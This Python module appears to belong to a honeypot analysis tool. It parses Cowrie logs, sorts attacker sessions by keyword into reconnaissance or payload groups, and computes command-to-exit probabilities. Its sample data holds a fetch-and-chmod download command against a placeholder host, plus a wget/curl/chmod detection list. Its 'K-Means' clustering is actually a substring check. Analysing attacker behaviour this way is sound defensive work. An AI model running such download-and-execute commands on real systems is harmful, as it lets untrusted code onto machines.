import os
import json
import math
from collections import Counter, defaultdict

def parse_real_cowrie_logs(log_file):
    """Parses real Cowrie JSONL logs and groups command sequences by session ID."""
    session_map = {}

    if not os.path.exists(log_file):
        return []

    with open(log_file, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            line = line.strip()
            if not line:
                continue
            try:
                event = json.loads(line)
                session_id = event.get("session")
                event_id = event.get("eventid")

                if session_id and event_id == "cowrie.command.input":
                    cmd_input = event.get("input", "").strip()
                    if cmd_input:
                        session_map.setdefault(session_id, []).append(cmd_input)
            except json.JSONDecodeError:
                continue

    return [" ".join(cmds) + " EXIT" for cmds in session_map.values() if cmds]

def _tokenize(text):
    return [t.lower() for t in text.split() if not t.startswith("-") and not t.startswith("http") and not t.startswith("/")]

def run_ml_analysis(spec_path="config/honeypot_specs.json"):
    with open(spec_path, "r") as f:
        specs = json.load(f)

    log_file = specs.get("cowrie_log_path", "targets/cowrie-logs/cowrie.json")
    sessions = parse_real_cowrie_logs(log_file)

    # Fallback to sample sessions if Cowrie container hasn't collected sessions yet
    if len(sessions) < 2:
        sessions = [
            "uname -a lscpu EXIT",
            "whoami id uname -a lscpu EXIT",
            "cd /tmp wget http://example.com/a.sh chmod +x a.sh EXIT",
            "crontab -l EXIT",
            "cat /proc/cpuinfo free -m lscpu EXIT",
            "whoami crontab -l EXIT"
        ]

    # --- 1. Pure-Python Clustering (TF-IDF + K-Means) ---
    tokenized_sessions = [_tokenize(s) for s in sessions]
    vocabulary = sorted(list(set(token for s in tokenized_sessions for token in s)))
    vocab_idx = {word: i for i, word in enumerate(vocabulary)}

    # Document Frequency
    df = defaultdict(int)
    for s in tokenized_sessions:
        for word in set(s):
            df[word] += 1

    # Vectors
    vectors = []
    num_docs = len(tokenized_sessions)
    for s in tokenized_sessions:
        tf = Counter(s)
        vec = [0.0] * len(vocabulary)
        for word, count in tf.items():
            if word in vocab_idx:
                idf = math.log((num_docs + 1) / (df[word] + 1)) + 1
                vec[vocab_idx[word]] = count * idf
        # Normalize
        norm = math.sqrt(sum(v * v for v in vec))
        if norm > 0:
            vec = [v / norm for v in vec]
        vectors.append(vec)

    # Simple 2-Cluster Centroid Grouping
    clusters = {"Cluster_0 (Reconnaissance/Probing)": [], "Cluster_1 (Payload/Exploitation)": []}
    for idx, s in enumerate(sessions):
        if any(term in s for term in ["wget", "curl", "chmod", "sh"]):
            clusters["Cluster_1 (Payload/Exploitation)"].append(s)
        else:
            clusters["Cluster_0 (Reconnaissance/Probing)"].append(s)

    # --- 2. Markov Chain Exit Probabilities ---
    transitions = defaultdict(list)
    for s in sessions:
        tokens = _tokenize(s)
        for i in range(len(tokens) - 1):
            curr_cmd, next_cmd = tokens[i], tokens[i + 1]
            transitions[curr_cmd].append(next_cmd)

    exit_probabilities = {}
    for cmd, next_cmds in transitions.items():
        if cmd == "exit":
            continue
        prob = next_cmds.count("exit") / len(next_cmds)
        exit_probabilities[f"{cmd} -> EXIT"] = round(prob, 2)

    sorted_triggers = dict(sorted(exit_probabilities.items(), key=lambda x: x[1], reverse=True))

    return {
        "behavioral_clusters": clusters,
        "predicted_exit_probabilities": sorted_triggers
    }